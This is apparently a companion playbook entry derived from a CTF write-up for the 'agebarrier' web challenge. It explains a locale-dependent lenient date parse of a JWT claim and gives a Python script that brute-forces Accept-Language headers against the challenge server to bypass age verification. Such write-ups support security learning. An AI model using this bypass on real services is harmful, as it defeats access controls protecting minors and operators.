# agebarrier

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ABBC66950F900B10`
> Repository: norske-nokkelsnikere/nns-ctf-2025
> Original path: writeups/web/agebarrier/Davidslingshot/README.md
> Source: https://github.com/norske-nokkelsnikere/nns-ctf-2025/blob/809215777309f17e658dcace45992410ed3f9883/writeups/web/agebarrier/Davidslingshot/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** Nns CTF 2025
**Difficulty:** 

## Description

The youngsters are easily bypassing age verification systems nowadays, so I made my very own bleeding-edge and future-proof age verification system. Surely, it's impenetrable?

## Concept

Normally, when you visit the website, it takes the current date and stores it inside a JWT token, then sends that token back. Example token for 30-08-2025:

## Objective

Reproduce the documented solution for agebarrier and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 🔍 Vulnerability
- 🔨 Exploit Script

## Tools

python

## Phases

### analysis: 🔍 Vulnerability

Normally, when you visit the website, it takes the current date and stores it inside a JWT token, then sends that token back. Example token for 30-08-2025:

```kotlin
@Service
class DefaultDateTimeFormatterProviderService : DateTimeFormatterProviderService {
    override fun get(): DateTimeFormatter {
        return DateTimeFormatter.ofLocalizedDate(FormatStyle.SHORT)
            .withLocale(LocaleContextHolder.getLocale())
            .withResolverStyle(ResolverStyle.LENIENT)
    }
}
val formatter = DateTimeFormatter.ofLocalizedDate(FormatStyle.SHORT)
    .withLocale(LocaleContextHolder.getLocale())        // uses request locale (Accept-Language)
    .withResolverStyle(ResolverStyle.LENIENT)          // lenient parsing

val issued = LocalDate.parse(claims["iss"], formatter)
```

**Expected:** eyJlcGsiOnsia3R5IjoiT0tQIiwiY3J2IjoiWDI1NTE5IiwieCI6IllCU0lfLWlsLVplN25naGZOT1dpV1lKczVQVHB5YUlKYnpuTk5fNmluajQifSwiZW5jIjoiQTI1NkdDTSIsImFsZyI6IkVDREgtRVMrQTI1NktXIn0.nWiW0Bjgb5x7wQWhXjJfe5NfcFDwKB8rqg6n2z_gUk3RkeXQFmz2zA.VY4BdY_vmGbCYZzP.9TbMpq7CnQPcY1Ca7jPORIv4Cr5eXQhIOUYs22h7rStK4zaaCi6hkpIb08rqHSoAiJmI6ZaEM934TyXrU-iPbNfxDYas26-lYJVKzESYfhgijLh2YVJr-vv_VtJzK8iFZv5nS9bf5sqHih0AlXlm87dFLcRQ49e7VMIy4yZf_SexZWw.OsEkYiAH1k9yN4J7vfb2TA

### exploitation: 🔨 Exploit Script

We brute force locales to find the one that tricks the server into accepting our token.

```python
import requests
import urllib3
import sys

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

BASE = "https://d0172ccd-4c60-4154-afd5-f8b291fef6c7.chall.nnsc.tf"  # change if needed
TIMEOUT = 10

def issue_token(session, issue_locale="en-US"):
    headers = {"Accept-Language": issue_locale}
    r = session.post(f"{BASE}/tokens", headers=headers, timeout=TIMEOUT, verify=False)
    r.raise_for_status()
    return r.json()["token"]

def try_claim(session, token, product_id=3, accept_language=None):
    headers = {}
    if accept_language:
        headers["Accept-Language"] = accept_language
    payload = {"token": token}
    r = session.post(f"{BASE}/products/{product_id}", json=payload, headers=headers, timeout=TIMEOUT, verify=False)
    return r

def main():
    s = requests.Session()
    print("[*] Issuing token...")
    try:
        token = <REDACTED_SECRET>, issue_locale="en-US")
    except Exception as e:
        print("[-] Failed to issue token:", e)
        sys.exit(1)
    print("[+] Got token (length {})".format(len(token)))

    locales = [
        "en-US", "en-GB", "fr-FR", "de-DE", "sv-SE", "fi-FI", "nl-NL",
        "it-IT", "es-ES", "pt-BR", "ru-RU", "zh-CN", "ja-JP", "ar-SA",
        "ko-KR", "da-DK", "nb-NO", "pl-PL", "cs-CZ"
    ]

    print("[*] Trying claim with different Accept-Language values...")
    for loc in locales:
        try:
            r = try_claim(s, token, product_id=3, accept_language=loc)
            status = r.status_code
            if status == 200:
                try:
                    body = r.json()
                except Exception:
                    body = r.text
                print(f"[!!!] Success with Accept-Language: {loc}")
                print("Response:", body)
                return
            else:
                print(f"[-] {loc}: HTTP {status}")
        except Exception as e:
            print(f"[-] {loc}: request failed ({e})")

    print("[*] None of the tested locales succeeded. Try more locales or tweak issuance locale.")

if __name__ == "__main__":
    main()
```

## Source

- Repository: `norske-nokkelsnikere/nns-ctf-2025`
- Path: `writeups/web/agebarrier/Davidslingshot/README.md`
- Commit: `809215777309f17e658dcace45992410ed3f9883`
- URL: https://github.com/norske-nokkelsnikere/nns-ctf-2025/blob/809215777309f17e658dcace45992410ed3f9883/writeups/web/agebarrier/Davidslingshot/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
